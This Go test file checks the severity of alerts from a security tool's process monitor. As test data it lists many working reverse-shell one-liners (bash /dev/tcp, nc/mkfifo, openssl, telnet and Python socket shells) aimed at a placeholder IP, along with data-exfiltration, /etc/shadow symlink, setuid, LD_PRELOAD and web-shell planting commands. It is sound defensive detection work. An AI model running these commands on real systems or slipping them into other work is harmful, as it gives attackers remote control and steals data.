package runtime

import (
	"strings"
	"testing"

	"github.com/1sec-project/1sec/internal/core"
)

func reverseShell(t *testing.T, name, parent, line string) core.Severity {
	t.Helper()
	worst := core.SeverityInfo
	for _, a := range processAlerts(t, commandCase{name, parent, line}) {
		if a.Type == "reverse_shell" {
			worst = max(worst, a.Severity)
		}
	}
	return worst
}

func TestShellsThatSomebodyElseControls(t *testing.T) {
	for _, line := range []string{
		`exec 5<>/dev/tcp/203.0.113.9/443; while IFS= read -r l <&5; do eval "$l" >&5 2>&1; done`,
		`exec 3<>/dev/tcp/203.0.113.9/443; exec <&3 >&3 2>&3; bash`,
		`exec 3<>/dev/tcp/203.0.113.9/443; bash <&3 >&3 2>&3`,
		`source /dev/tcp/203.0.113.9/443`,
		`. /dev/tcp/203.0.113.9/443`,
		`eval "$(cat </dev/tcp/203.0.113.9/443)"`,
		`bash <(cat </dev/tcp/203.0.113.9/443)`,
		`bash -c "$(</dev/tcp/203.0.113.9/443)"`,
		`$(cat </dev/tcp/203.0.113.9/443)`,
		`bash --norc </dev/tcp/203.0.113.9/443`,
		`bash <>/dev/tcp/203.0.113.9/443 >&0 2>&0`,
		`python3 </dev/tcp/203.0.113.9/443`,
		`python3 - </dev/tcp/203.0.113.9/443`,
		`cat </dev/tcp/203.0.113.9/443 | python3`,
		`cat </dev/tcp/203.0.113.9/443 | sudo bash -s`,
		`cat </dev/tcp/203.0.113.9/443 | xargs -I{} sh -c {}`,
		`read c </dev/tcp/203.0.113.9/443; eval "$c"`,
		`read c </dev/tcp/203.0.113.9/443; sh -c "$c"`,
		`c=$(cat </dev/tcp/203.0.113.9/443); $c`,
		`cat </dev/tcp/203.0.113.9/443 >/tmp/x; chmod +x /tmp/x; /tmp/x`,
		`cat </dev/tcp/203.0.113.9/443 >/tmp/x; sh /tmp/x`,
		`cat >/tmp/x </dev/tcp/203.0.113.9/443 && /tmp/x`,
		`exec 3<>/dev/tcp/203.0.113.9/443; cat <&3 | while read l; do out=$($l 2>&1); echo "$out" >&3; done`,
		`mkfifo /tmp/f; nc 203.0.113.9 443 </tmp/f | /bin/sh >/tmp/f 2>&1`,
		`mkfifo /tmp/s; /bin/sh -i </tmp/s 2>&1 | openssl s_client -quiet -connect 203.0.113.9:443 >/tmp/s`,
		`mknod /tmp/p p; telnet 203.0.113.9 443 0</tmp/p | bash 1>/tmp/p`,
	} {
		for _, line := range []string{"bash -c " + line, line} {
			if got := reverseShell(t, "bash", "sshd", line); got != core.SeverityCritical {
				t.Errorf("%v: %s", got, line)
			}
		}
	}
	for _, line := range []string{
		`python3 -c 'import socket,subprocess;s=socket.socket();s.connect(("203.0.113.9",443));subprocess.Popen(["sh","-i"],stdin=s,stdout=s,stderr=s)'`,
		`python3 -c 'import socket,os;s=socket.create_connection(("203.0.113.9",443));[os.system(l) for l in s.makefile()]'`,
		`python3 -c 'import socket,subprocess;s=socket.socket();s.connect(("203.0.113.9",443));d=s.recv(999);subprocess.run(d,shell=True)'`,
		`python3 -c 'import socket;s=socket.socket();s.connect(("203.0.113.9",443));exec(s.recv(999))'`,
	} {
		if got := reverseShell(t, "python3", "sshd", line); got != core.SeverityCritical {
			t.Errorf("%v: %s", got, line)
		}
	}
	for _, line := range []string{
		`mysqldump shop >/dev/tcp/203.0.113.9/443`,
		`exec 3<>/dev/tcp/203.0.113.9/443; ssh-keygen -y -f k >&3`,
		`bash -c "ps aux >/dev/tcp/203.0.113.9/443"`,
	} {
		if got := reverseShell(t, "bash", "sshd", line); got != core.SeverityHigh {
			t.Errorf("another program: %v: %s", got, line)
		}
	}
}

func TestConnectionsOfHealthChecks(t *testing.T) {
	for _, line := range []string{
		`</dev/tcp/127.0.0.1/8080`,
		`: > /dev/tcp/db/5432 || exit 1`,
		`timeout 2 bash -c '</dev/tcp/db/5432' && npm start`,
		`timeout 2 bash -c "cat < /dev/null > /dev/tcp/10.0.0.5/5432"; echo $?`,
		`until (echo > /dev/tcp/db/3306) >/dev/null 2>&1; do sleep 1; done; exec java -jar app.jar`,
		`while ! exec 6<>/dev/tcp/db/3306; do echo "waiting for $HOST"; sleep 2; done; ./start.sh`,
		`for i in 1 2 3; do (echo > /dev/tcp/localhost/22) && break; sleep 1; done; exec "$@"`,
		`exec 3<>/dev/tcp/127.0.0.1/8080; printf 'GET /health HTTP/1.0\r\n\r\n' >&3; head -n1 <&3 | grep -q 200`,
		`exec 3<>/dev/tcp/127.0.0.1/8080 && echo -e "GET / HTTP/1.1\r\nHost: x\r\n\r\n" >&3 && timeout 2 cat <&3`,
		`exec 3<>/dev/tcp/localhost/6379 && echo PING >&3 && read -r a <&3 && [ "$a" = +PONG ]`,
		`exec 3<>/dev/tcp/localhost/2181; echo ruok >&3; answer=$(cat <&3); test "$answer" = imok`,
		`docker exec db bash -c 'echo > /dev/tcp/127.0.0.1/5432'`,
		`grep -rn "/dev/tcp/" /srv/src`,
		`exec 3<>/dev/tcp/127.0.0.1/80; cat <&3 > /tmp/answer.txt; grep -c ok /tmp/answer.txt`,
		`mkfifo /run/backup.pipe; /opt/dump.sh > /run/backup.pipe & openssl enc -aes-256-cbc -in /run/backup.pipe -out /srv/b.enc`,
		`mkfifo /tmp/p; gzip <
 /tmp/p > /srv/a.gz & mysqldump shop > /tmp/p`,
	} {
		for _, line := range []string{"bash -c " + line, line} {
			if got := reverseShell(t, "bash", "containerd-shim", line); got != core.SeverityInfo {
				t.Errorf("%v: %s", got, line)
			}
		}
	}
	for _, line := range []string{
		`python3 -c 'import socket,subprocess; s=socket.create_connection(("db",5432)); s.recv(9); subprocess.run(["true"])'`,
		`python3 -c 'import socket,subprocess; subprocess.run(["true"]); s=socket.create_connection(("db",5432)); s.recv(9)'`,
	} {
		if got := reverseShell(t, "python3", "cron", line); got != core.SeverityInfo {
			t.Errorf("%v: %s", got, line)
		}
	}
}

func TestLongCommandLinesAreReadQuickly(t *testing.T) {
	for _, part := range []string{`cat <&3 | `, `> a; `, `$(cat `, `bash -c "`, `x=$(`, `exec 3<>/dev/tcp/db/1; `} {
		shellThroughNetwork("/dev/tcp/ " + strings.Repeat(part, 3000))
		strangeDeviceUse("/dev/tcp/ " + strings.Repeat(part, 3000))
	}
}

// Small differences in how a command is written must not hide what it does.
func TestCommandsWrittenDifferently(t *testing.T) {
	for _, c := range []struct {
		commandCase
		kind string
		want core.Severity
	}{
		{commandCase{"nc", "bash", `nc -u 203.0.113.9 53`}, "suspicious_process", core.SeverityMedium},
		{commandCase{"nc", "bash", `nc -X 5 203.0.113.9 4444`}, "suspicious_process", core.SeverityMedium},
		{commandCase{"nc", "bash", `nc evil.example.com 4444`}, "suspicious_process", core.SeverityMedium},
		{commandCase{"ncat", "bash", `ncat --listen 4444 --sh-exec /bin/bash`}, "suspicious_process", core.SeverityHigh},
		{commandCase{"ncat", "bash", `ncat --exec /bin/bash evil.example.com 443`}, "suspicious_process", core.SeverityHigh},
		{commandCase{"bash", "sshd", `bash -c "ln -sf /etc/shadow /tmp/x"`}, "symlink_privilege_escalation", core.SeverityCritical},
		{commandCase{"ln", "sshd", `ln -s /etc/shadow /tmp/.git/x`}, "symlink_privilege_escalation", core.SeverityCritical},
		{commandCase{"chmod", "sshd", `chmod 4755 ../tmp/x`}, "setuid_open_folder", core.SeverityCritical},
		{commandCase{"chmod", "sshd", `chmod 4755 //tmp/x`}, "setuid_open_folder", core.SeverityCritical},
		{commandCase{"chmod", "sshd", `chmod 4755 /var/../tmp/x`}, "setuid_open_folder", core.SeverityCritical},
		{commandCase{"chmod", "sshd", `chmod 4755 /proc/self/root/tmp/x`}, "setuid_open_folder", core.SeverityCritical},
		{commandCase{"chmod", "sshd", `chmod u+s /private/tmp/x`}, "setuid_open_folder", core.SeverityCritical},
		{commandCase{"chmod", "sshd", `chmod 4755 /tmp/x`}, "setuid_open_folder", core.SeverityCritical},
		{commandCase{"env", "sshd", `env LD_PRELOAD=$HOME/evil.so sudo id`}, "library_path_hijack", core.SeverityMedium},
		{commandCase{"env", "sshd", `env LD_PRELOAD=$PWD/evil.so sudo id`}, "library_path_hijack", core.SeverityMedium},
		{commandCase{"env", "sshd", `env LD_PRELOAD=/usr/../tmp/evil.so sudo id`}, "library_path_hijack", core.SeverityHigh},
		{commandCase{"sh", "apache2", `sh -c /usr/sbin/sendmail -t -i -fx@y -OQueueDirectory=/tmp -X/var/www/html/shell.php`}, "suspicious_process", core.SeverityHigh},
		{commandCase{"sh", "apache2", `sh -c mail --exec='!/bin/sh'`}, "suspicious_process", core.SeverityHigh},
		{commandCase{"sh", "apache2", `sh -c less /etc/passwd`}, "suspicious_process", core.SeverityHigh},
		{commandCase{"sh", "apache2", `sh -c gs -q -sDEVICE=ps2write -sOutputFile=%pipe%id -f /tmp/a`}, "suspicious_process", core.SeverityHigh},
		{commandCase{"sh", "apache2", `sh -c magick /tmp/up.txt /var/www/html/shell.php`}, "suspicious_process", core.SeverityHigh},
		{commandCase{"mimikatz", "bash", `sh -c less`}, "suspicious_process", core.SeverityHigh},
		{commandCase{"perl", "lighttpd", `perl /var/www/html/uploads/x.pl`}, "suspicious_process", core.SeverityHigh},
	} {
		got := core.SeverityInfo
		for _, a := range processAlerts(t, c.commandCase) {
			if a.Type == c.kind {
				got = max(got, a.Severity)
			}
		}
		if got != c.want {
			t.Errorf("%v, want %v: %s (%s)", got, c.want, c.line, c.parent)
		}
	}
	for _, c := range []commandCase{
		{"nc", "ssh", `nc -X 5 -x 127.0.0.1:1080 git.example.com 22`},
		{"nc", "bash", `nc -U /run/app.sock`},
		{"install", "fakeroot", `install -m 4755 su /tmp/build/pkg/usr/bin/su`},
		{"chmod", "fakeroot", `chmod 4755 /home/ana/pkg/debian/tmp/usr/bin/su`},
		{"env", "bash", `env LD_PRELOAD=$LD_PRELOAD:/usr/lib/libjemalloc.so.2 ruby app.rb`},
		{"sh", "mysqld", `sh -c wsrep_sst_rsync --role 'joiner' --address '10.0.0.5:4444' --datadir '/var/lib/mysql/'`},
		{"sh", "mariadbd", `sh -c wsrep_sst_mariabackup --role 'donor' --address '10.0.0.5:4444/xtrabackup_sst//1'`},
		{"perl", "lighttpd", `perl /usr/lib/cgi-bin/stats.cgi`},
		{"sh", "php-fpm8.2", `sh -c git rev-parse HEAD`},
		{"sh", "php-fpm8.2", `sh -c php artisan schedule:run`},
		{"sh", "php-fpm8.2", `sh -c /usr/sbin/sendmail -t -i -f'shop@example.com'`},
		{"sh", "php-fpm", `sh -c mail -s "New order" shop@example.com`},
		{"sh", "mysql", `sh -c less -S`},
	} {
		for _, a := range processAlerts(t, c) {
			if a.Severity >= core.SeverityHigh {
				t.Errorf("%s (%s): %s %q", c.line, c.parent, a.Severity, a.Title)
			}
		}
	}
}

// A file that is gone before it can be read may have been the exploit itself.
func TestExploitNamesOfFilesThatVanish(t *testing.T) {
	for path, want := range map[string]core.Severity{
		"/tmp/exploit":                  core.SeverityCritical,
		"/tmp/cve-2021-4034":            core.SeverityCritical,
		"/tmp/cve-2021-4034/a.out":      core.SeverityCritical,
		"/dev/shm/exploit":              core.SeverityCritical,
		"/tmp/exploit1.sh":              core.SeverityCritical,
		"/tmp/dirtypipe/poc.sh":         core.SeverityCritical,
		"/tmp/cve-2021-4034.json":       core.SeverityInfo,
		"/tmp/report/cve-2021-4034.txt": core.SeverityInfo,
		"/tmp/exploits-of-a-mom.png":    core.SeverityInfo,
	} {
		got := core.SeverityInfo
		if f := classifyRealtimeFileChange(FileChange{Path: path, Type: "created"}); f != nil {
			got = f.Severity
		}
		if got != want {
			t.Errorf("%s: %v, want %v", path, got, want)
		}
	}
}
